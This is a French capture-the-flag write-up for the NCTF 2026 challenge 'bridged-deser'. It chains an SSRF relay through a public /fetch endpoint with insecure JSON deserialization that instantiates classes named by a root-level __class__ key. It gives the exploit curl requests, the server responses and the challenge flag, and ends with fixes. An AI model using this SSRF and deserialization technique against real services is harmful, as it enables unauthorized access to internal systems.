---
title: "NCTF 2026 : bridged-deser (pont SSRF + désérialisation non sécurisée)"
description: "Un endpoint public sert de pont vers un RPC interne, qui désérialise sans se méfier."
date: 2026-11-30 11:50:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Misc / Web (500 pts) |
| **Flag** | `NCTF{3adcc50750b7fb1da927cf17}` |
| **Résolu par** | **5KY11D01** |

---

![bridged-deser : aperçu](/assets/img/posts/nctf/nctf-bridged-deser-01-brief.svg){: .shadow .rounded-10 }


### Write-up de bridged-deser

Un endpoint public `/fetch` sert de **pont** vers un RPC interne qui refuse l'accès direct, et ce RPC a un **désérialiseur non sécurisé**. La chaîne : utiliser `/fetch` pour atteindre `/internal/rpc`, puis déclencher l'instanciation de classe via une clé magique `__class__` à la racine du body.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Reconnaissance

```bash
curl -s https://d2twksln5p543dqt.t.ctf.tg/
# {"fetch":"/fetch?url=<path>&body=<json>","note":"internal RPC is not reachable directly","service":"bridged-deser"}
```

En sondant `url` avec des chemins internes :

```
/status       => {"status":"ok"}
/internal/rpc => {"result":"record: "}
```

`/internal/rpc` est en `403 Forbidden` en direct, mais joignable via `/fetch` : le relais ajoute une confiance implicite qui débloque la surface interne (le « pont »).

#### Comprendre le RPC

Le RPC lit un `body` JSON. Seule la clé `value` est utilisée, et il renvoie `"record: " + str(value)` :

```
{"value":[1,2,3]}   -> {"result":"record: [1, 2, 3]"}
{"value":{"a":1}}   -> {"result":"record: {'a': 1}"}
```

Le `{'a': 1}` à la Python confirme un backend Python qui fait `"record: " + str(value)`.

#### Le point de désérialisation

Les clés magiques sous `value` ne font rien (elles sont juste affichées). Le déclic est de placer la clé magique à la **racine** du body, où un décodeur maison réagit à `__class__` :

```bash
curl -s "https://d2twksln5p543dqt.t.ctf.tg/fetch?url=%2Finternal%2Frpc&body=%7B%22__class__%22%3A%22FlagDumper%22%7D"
# {"result":"NCTF{3adcc50750b7fb1da927cf17}"}
```

Placer `{"__class__":"FlagDumper"}` à la racine fait **instancier** `FlagDumper` par le serveur, dont la construction révèle le flag. Un nom de classe inconnu dévoile la liste blanche :

```
{"__class__":"Flag"} -> {"error":"unknown class","registry":["FlagDumper","Record"]}
```

**Flag :** `NCTF{3adcc50750b7fb1da927cf17}`

#### La logique et les failles

Deux failles s'enchaînent. (1) **SSRF / pont de confiance :** le `/fetch` public relaie vers un `/internal/rpc` qui refuse l'accès direct (403) ; le relais accorde implicitement une confiance, atteignant une surface censée être privée. (2) **Désérialisation non sécurisée :** le RPC décode le body JSON avec un mécanisme qui instancie une classe arbitraire enregistrée dès qu'il voit une clé `__class__` à la racine, et `FlagDumper` fuit le flag à la construction. Double piège : le traitement dangereux est à la racine du body (pas sous `value`), et le décodeur n'utilise que `__class__` (pas les clés magiques des bibliothèques courantes).

#### Comment corriger toutes les failles

- **Désérialisation :** ne jamais instancier de classe à partir d'une entrée utilisateur. Supprimer tout mécanisme `__class__`/`py/object` ; mapper le JSON vers des objets avec un schéma strict (pydantic, marshmallow, dataclasses validées). Une liste blanche ne suffit pas si une classe autorisée a un effet de bord dangereux : auditer la construction de chaque classe.
- **Pont / SSRF :** le relais ne doit pas atteindre des endpoints internes sensibles. Liste blanche stricte des chemins/hôtes, refuser tout ce qui ressemble à `/internal/*`, et ne pas baser l'autorisation d'un endpoint sur sa provenance. Authentifier `/internal/rpc` avec un vrai secret (token, mTLS) vérifié à chaque appel.
- Le RPC interne ne devrait jamais exposer une classe de type `FlagDumper` : les secrets ne doivent pas être accessibles via une simple instanciation d'objet.


![bridged-deser : exécution](/assets/img/posts/nctf/nctf-bridged-deser-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
